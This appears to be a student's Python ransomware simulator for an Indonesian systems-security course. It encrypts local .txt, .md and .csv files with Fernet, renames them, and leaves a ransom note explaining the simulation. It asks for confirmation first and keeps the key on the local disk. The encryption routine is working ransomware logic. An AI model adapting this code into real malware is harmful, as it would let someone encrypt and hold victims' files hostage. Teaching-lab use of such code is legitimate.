"""
RANSOMWARE SIMULATOR - UNTUK TUJUAN EDUKASI
Mata Kuliah: Keamanan Sistem
Dibuat untuk simulasi dalam lingkungan virtual machine
"""

import os
from cryptography.fernet import Fernet
import datetime

class RansomwareSimulator:
    def __init__(self):
        self.key = None
        self.key_file = "key_penawar.key"
        self.target_extensions = ['.txt', '.md', '.csv']  # Hanya file aman
        self.ransom_note = "README_PENTING.txt"
        
    def generate_key(self):
        """Menghasilkan kunci enkripsi"""
        self.key = Fernet.generate_key()
        # Simpan kunci (dalam simulasi nyata, kunci ini dikirim ke attacker)
        with open(self.key_file, 'wb') as key_file:
            key_file.write(self.key)
        print(f"[+] Kunci enkripsi tersimpan di {self.key_file}")
        return self.key
    
    def get_files(self, path='.'):
        """Mencari file yang akan dienkripsi"""
        files_to_encrypt = []
        for root, dirs, files in os.walk(path):
            # Hindari folder sistem dan folder berbahaya
            if 'venv' in root or '.git' in root or '__pycache__' in root:
                continue
                
            for file in files:
                file_path = os.path.join(root, file)
                # Cek ekstensi file
                if any(file.endswith(ext) for ext in self.target_extensions):
                    # Hindari file kunci dan file program itu sendiri
                    if file != self.key_file and file != 'virus_ransomware.py' and file != 'antivirus_penawar.py':
                        files_to_encrypt.append(file_path)
        
        return files_to_encrypt
    
    def encrypt_file(self, file_path, cipher):
        """Mengenkripsi satu file"""
        try:
            with open(file_path, 'rb') as file:
                file_data = file.read()
            
            encrypted_data = cipher.encrypt(file_data)
            
            with open(file_path, 'wb') as file:
                file.write(encrypted_data)
            
            # Ubah nama file sebagai tanda terinfeksi
            new_path = file_path + '.encrypted'
            os.rename(file_path, new_path)
            
            return True
        except Exception as e:
            print(f"[-] Gagal enkripsi {file_path}: {e}")
            return False
    
    def create_ransom_note(self):
        """Membuat catatan tebusan (simulasi)"""
        note_content = f"""
==================================================
⚠️  PERINGATAN: SIMULASI KEAMANAN SISTEM ⚠️
==================================================

Tanggal: {datetime.datetime.now()}

INFORMASI PENTING:
Ini adalah SIMULASI VIRUS untuk tugas mata kuliah Keamanan Sistem.
TIDAK ADA DATA YANG RUSAK ATAU HILANG.

File Anda telah dienkripsi untuk tujuan demonstrasi.
Untuk mengembalikan file, gunakan program antivirus yang telah disediakan.

CARA PENANGGULANGAN:
1. Jangan panik - ini hanya simulasi
2. Jalankan file 'antivirus_penawar.py'
3. Program akan mendekripsi semua file Anda

CATATAN KEAMANAN:
- Dalam kasus nyata, JANGAN PERNAH membayar tebusan
- Selalu backup data penting Anda
- Gunakan antivirus terpercaya

==================================================
Simulasi untuk: Tugas Keamanan Sistem - Semester 6
==================================================
"""
        with open(self.ransom_note, 'w', encoding='utf-8') as note:
            note.write(note_content)
        print(f"[+] Catatan dibuat: {self.ransom_note}")
    
    def run_attack(self):
        """Menjalankan simulasi serangan"""
        print("\n" + "="*50)
        print("  RANSOMWARE SIMULATOR - MODE SERANGAN")
        print("="*50)
        print("[!] PERINGATAN: Hanya untuk VM/lingkungan terisolasi!")
        print("[!] Pastikan Anda sudah backup file penting\n")
        
        # Konfirmasi
        confirm = input("Lanjutkan simulasi? (y/n): ")
        if confirm.lower() != 'y':
            print("[-] Simulasi dibatalkan")
            return
        
        # Generate kunci
        key = self.generate_key()
        cipher = Fernet(key)
        
        # Cari target file
        target_files = self.get_files()
        
        if not target_files:
            print("[-] Tidak ada file target ditemukan")
            print("[*] Buat file .txt dulu untuk testing")
            self.create_test_files()
            target_files = self.get_files()
        
        # Enkripsi file
        success_count = 0
        print(f"\n[*] Menemukan {len(target_files)} file target")
        
        for file_path in target_files:
            if self.encrypt_file(file_path, cipher):
                print(f"[✓] Terenkripsi: {file_path}")
                success_count += 1
        
        # Buat catatan
        self.create_ransom_note()
        
        print(f"\n[✓] SERANGAN SELESAI!")
        print(f"[✓] {success_count} file berhasil dienkripsi")
        print(f"[!] File diubah menjadi [nama].encrypted")
        print(f"[!] Kunci tersimpan di: {self.key_file}")
        print(f"[!] Baca {self.ransom_note} untuk info lebih lanjut")
    
    def create_test_files(self):
        """Membuat file testing jika belum ada"""
        test_files = {
            'data_pribadi.txt': 'Nama: Mahasiswa Semester 6\nNIM: 12345678\nJurusan: Keamanan Sistem',
            'catatan_kuliah.txt': 'Mata Kuliah Keamanan Sistem sangat menarik.\nKita belajar tentang virus dan antivirus.',
            'password.txt': 'email: mahasiswa@univ.ac.id\npassword: rahasia123',
            'tugas.txt': 'Tugas: Membuat virus simulator dan antivirus'
        }
        
        print("[*] Membuat file testing...")
        for filename, content in test_files.items():
            with open(filename, 'w', encoding='utf-8') as f:
                f.write(content)
            print(f"[+] File dibuat: {filename}")

# Jalankan jika file ini dieksekusi langsung
if __name__ == "__main__":
    print("="*60)
    print("VIRUS SIMULATOR - Tugas Keamanan Sistem")
    print("PERINGATAN: Jalankan di VIRTUAL MACHINE saja!")
    print("="*60)
    
    ransomware = RansomwareSimulator()
    ransomware.run_attack()
